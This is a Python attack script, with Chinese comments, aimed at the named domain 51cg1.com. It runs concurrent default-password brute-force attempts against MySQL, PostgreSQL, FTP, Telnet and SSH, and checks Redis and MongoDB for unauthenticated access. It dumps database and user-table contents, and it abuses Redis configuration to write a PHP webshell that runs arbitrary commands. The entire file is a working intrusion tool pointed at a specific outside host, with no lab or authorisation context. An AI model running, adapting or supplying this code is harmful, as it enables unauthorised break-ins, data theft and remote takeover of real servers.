# -*- coding: utf-8 -*-
"""
完整攻击链 - 51cg1.com
多线程并发攻击所有发现的端口
"""

import socket
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

target = "51cg1.com"
results = []
lock = threading.Lock()

def log_result(message, level="INFO"):
    """线程安全的日志记录"""
    with lock:
        timestamp = time.strftime("%H:%M:%S")
        print(f"[{timestamp}] [{level}] {message}")
        results.append(f"[{timestamp}] [{level}] {message}")

def test_mysql():
    """MySQL弱密码攻击"""
    log_result("Starting MySQL attack...", "ATTACK")
    try:
        import pymysql
        passwords = ['', 'root', '123456', 'admin', 'password', 'mysql', '123456789']
        
        for pwd in passwords:
            try:
                log_result(f"MySQL: Testing root/{pwd if pwd else '(empty)'}")
                conn = pymysql.connect(
                    host=target,
                    port=3306,
                    user='root',
                    password=pwd,
                    connect_timeout=5
                )
                log_result(f"🔥 MYSQL BREACH! Password: {pwd if pwd else '(empty)'}", "SUCCESS")
                
                cursor = conn.cursor()
                cursor.execute("SHOW DATABASES")
                dbs = cursor.fetchall()
                log_result(f"Databases found: {[db[0] for db in dbs]}", "SUCCESS")
                
                # 查找Typecho数据库
                for db in dbs:
                    if 'typecho' in db[0].lower() or 'blog' in db[0].lower() or 'web' in db[0].lower():
                        log_result(f"Target database: {db[0]}", "SUCCESS")
                        cursor.execute(f"USE {db[0]}")
                        cursor.execute("SHOW TABLES")
                        tables = cursor.fetchall()
                        
                        for table in tables:
                            if 'user' in table[0].lower():
                                log_result(f"User table found: {table[0]}", "SUCCESS")
                                cursor.execute(f"SELECT * FROM {table[0]} LIMIT 5")
                                users = cursor.fetchall()
                                log_result(f"Users: {users}", "SUCCESS")
                
                conn.close()
                return True
            except pymysql.err.OperationalError:
                pass
            except Exception as e:
                log_result(f"MySQL error: {e}", "ERROR")
                break
        
        log_result("MySQL: All passwords failed", "FAIL")
        return False
    except ImportError:
        log_result("pymysql not installed", "ERROR")
        return False

def test_redis():
    """Redis未授权访问/弱密码"""
    log_result("Starting Redis attack...", "ATTACK")
    try:
        import redis
        
        # 尝试无密码连接
        try:
            log_result("Redis: Testing no password...")
            r = redis.Redis(host=target, port=6379, socket_timeout=5)
            r.ping()
            log_result("🔥 REDIS BREACH! No password required!", "SUCCESS")
            
            keys = r.keys('*')
            log_result(f"Redis keys found: {len(keys)}", "SUCCESS")
            if keys:
                log_result(f"Sample keys: {keys[:5]}", "SUCCESS")
            
            # 尝试写入webshell
            try:
                log_result("Attempting to write webshell...", "ATTACK")
                web_dirs = ['/var/www/html', '/usr/share/nginx/html', '/www', '/home/www']
                for web_dir in web_dirs:
                    try:
                        r.config_set('dir', web_dir)
                        r.config_set('dbfilename', 'shell.php')
                        r.set('shell', '<?php system($_GET["cmd"]); ?>')
                        r.save()
                        log_result(f"🔥 WEBSHELL WRITTEN: {web_dir}/shell.php", "SUCCESS")
                        log_result(f"Access: http://{target}/shell.php?cmd=id", "SUCCESS")
                        break
                    except:
                        pass
            except Exception as e:
                log_result(f"Webshell write failed: {e}", "FAIL")
            
            return True
        except redis.exceptions.AuthenticationError:
            log_result("Redis requires password, trying weak passwords...", "INFO")
            passwords = ['redis', '123456', 'admin', 'password']
            for pwd in passwords:
                try:
                    log_result(f"Redis: Testing password {pwd}")
                    r = redis.Redis(host=target, port=6379, password=pwd, socket_timeout=5)
                    r.ping()
                    log_result(f"🔥 REDIS BREACH! Password: {pwd}", "SUCCESS")
                    return True
                except:
                    pass
            log_result("Redis: All passwords failed", "FAIL")
            return False
        except Exception as e:
            log_result(f"Redis connection failed: {e}", "FAIL")
            return False
    except ImportError:
        log_result("redis not installed", "ERROR")
        return False

def test_mongodb():
    """MongoDB未授权访问"""
    log_result("Starting MongoDB attack...", "ATTACK")
    try:
        from pymongo import MongoClient
        
        try:
            log_result("MongoDB: Testing no auth...")
            client = MongoClient(target, 27017, serverSelectionTimeoutMS=5000)
            dbs = client.list_database_names()
            log_result(f"🔥 MONGODB BREACH! No auth required!", "SUCCESS")
            log_result(f"Databases: {dbs}", "SUCCESS")
            
            for db_name in dbs:
                if 'typecho' in db_name.lower() or 'blog' in db_name.lower() or 'web' in db_name.lower():
                    log_result(f"Target database: {db_name}", "SUCCESS")
                    db = client[db_name]
                    collections = db.list_collection_names()
                    log_result(f"Collections: {collections}", "SUCCESS")
            
            client.close()
            return True
        except Exception as e:
            log_result(f"MongoDB connection failed: {e}", "FAIL")
            return False
    except ImportError:
        log_result("pymongo not installed", "ERROR")
        return False

def test_postgresql():
    """PostgreSQL弱密码"""
    log_result("Starting PostgreSQL attack...", "ATTACK")
    try:
        import psycopg2
        
        passwords = ['', 'postgres', '123456', 'admin', 'password']
        for pwd in passwords:
            try:
                log_result(f"PostgreSQL: Testing postgres/{pwd if pwd else '(empty)'}")
                conn = psycopg2.connect(
                    host=target,
                    port=5432,
                    user='postgres',
                    password=pwd,
                    connect_timeout=5
                )
                log_result(f"🔥 POSTGRESQL BREACH! Password: {pwd if pwd else '(empty)'}", "SUCCESS")
                
                cursor = conn.cursor()
                cursor.execute("SELECT datname FROM pg_database")
                dbs = cursor.fetchall()
                log_result(f"Databases: {[db[0] for db in dbs]}", "SUCCESS")
                
                conn.close()
                return True
            except:
                pass
        
        log_result("PostgreSQL: All passwords failed", "FAIL")
        return False
    except ImportError:
        log_result("psycopg2 not installed", "ERROR")
        return False

def test_ftp():
    """FTP匿名登录/弱密码"""
    log_result("Starting FTP attack...", "ATTACK")
    try:
        from ftplib import FTP
        
        # 尝试匿名登录
        try:
            log_result("FTP: Testing anonymous login...")
            ftp = FTP(timeout=5)
            ftp.connect(target, 21)
            ftp.login('anonymous', '')
            log_result("🔥 FTP BREACH! Anonymous login successful!", "SUCCESS")
            log_result(f"FTP files: {ftp.nlst()}", "SUCCESS")
            ftp.quit()
            return True
        except:
            pass
        
        # 尝试弱密码
        users = ['admin', 'ftp', 'root']
        passwords = ['admin', '123456', 'password', 'ftp']
        for user in users:
            for pwd in passwords:
                try:
                    log_result(f"FTP: Testing {user}/{pwd}")
                    ftp = FTP(timeout=5)
                    ftp.connect(target, 21)
                    ftp.login(user, pwd)
                    log_result(f"🔥 FTP BREACH! {user}/{pwd}", "SUCCESS")
                    ftp.quit()
                    return True
                except:
                    pass
        
        log_result("FTP: All attempts failed", "FAIL")
        return False
    except ImportError:
        log_result("ftplib not available", "ERROR")
        return False

def test_telnet():
    """Telnet弱密码"""
    log_result("Starting Telnet attack...", "ATTACK")
    try:
        import telnetlib
        
        users = ['root', 'admin']
        passwords = ['root', 'admin', '123456', 'password']
        
        for user in users:
            for pwd in passwords:
                try:
                    log_result(f"Telnet: Testing {user}/{pwd}")
                    tn = telnetlib.Telnet(target, 23, timeout=5)
                    tn.read_until(b"login: ", timeout=3)
                    tn.write(user.encode('ascii') + b"\n")
                    tn.read_until(b"Password: ", timeout=3)
                    tn.write(pwd.encode('ascii') + b"\n")
                    
                    response = tn.read_some()
                    if b"$" in response or b"#" in response or b">" in response:
                        log_result(f"🔥 TELNET BREACH! {user}/{pwd}", "SUCCESS")
                        tn.close()
                        return True
                    tn.close()
                except:
                    pass
        
        log_result("Telnet: All attempts failed", "FAIL")
        return False
    except ImportError:
        log_result("telnetlib not available", "ERROR")
        return False

def test_ssh():
    """SSH弱密码（需要paramiko）"""
    log_result("Starting SSH attack...", "ATTACK")
    try:
        import paramiko
        
        users = ['root', 'admin']
        passwords = ['root', 'admin', '123456', 'password']
        
        for user in users:
            for pwd in passwords:
                try:
                    log_result(f"SSH: Testing {user}/{pwd}")
                    ssh = paramiko.SSHClient()
                    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    ssh.connect(target, 22, username=user, password=pwd, timeout=5)
                    log_result(f"🔥 SSH BREACH! {user}/{pwd}", "SUCCESS")
                    ssh.close()
                    return True
                except:
                    pass
        
        log_result("SSH: All attempts failed", "FAIL")
        return False
    except ImportError:
        log_result("paramiko not installed (optional)", "INFO")
        return False

def main():
    print("="*80)
    print("🎯 FULL ATTACK CHAIN - 51cg1.com")
    print("="*80)
    print(f"Target: {target}")
    print(f"Time: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    print("="*80)
    print()
    
    # 定义所有攻击任务
    attacks = [
        ("MySQL", test_mysql),
        ("Redis", test_redis),
        ("MongoDB", test_mongodb),
        ("PostgreSQL", test_postgresql),
        ("FTP", test_ftp),
        ("Telnet", test_telnet),
        ("SSH", test_ssh),
    ]
    
    # 并发执行所有攻击
    log_result("Starting concurrent attacks on all services...", "INFO")
    print()
    
    with ThreadPoolExecutor(max_workers=7) as executor:
        future_to_attack = {executor.submit(attack_func): name for name, attack_func in attacks}
        
        for future in as_completed(future_to_attack):
            attack_name = future_to_attack[future]
            try:
                success = future.result()
                if success:
                    log_result(f"{attack_name} attack completed successfully", "INFO")
            except Exception as e:
                log_result(f"{attack_name} attack exception: {e}", "ERROR")
    
    # 总结
    print()
    print("="*80)
    print("🎯 ATTACK SUMMARY")
    print("="*80)
    
    success_count = sum(1 for r in results if "BREACH" in r)
    print(f"\nTotal breaches: {success_count}")
    print("\nSuccessful attacks:")
    for r in results:
        if "BREACH" in r or "SUCCESS" in r:
            print(f"  {r}")
    
    print("\n" + "="*80)
    
    # 保存结果
    with open("attack_chain_results.txt", "w", encoding="utf-8") as f:
        f.write("\n".join(results))
    log_result("Results saved to attack_chain_results.txt", "INFO")

if __name__ == "__main__":
    main()
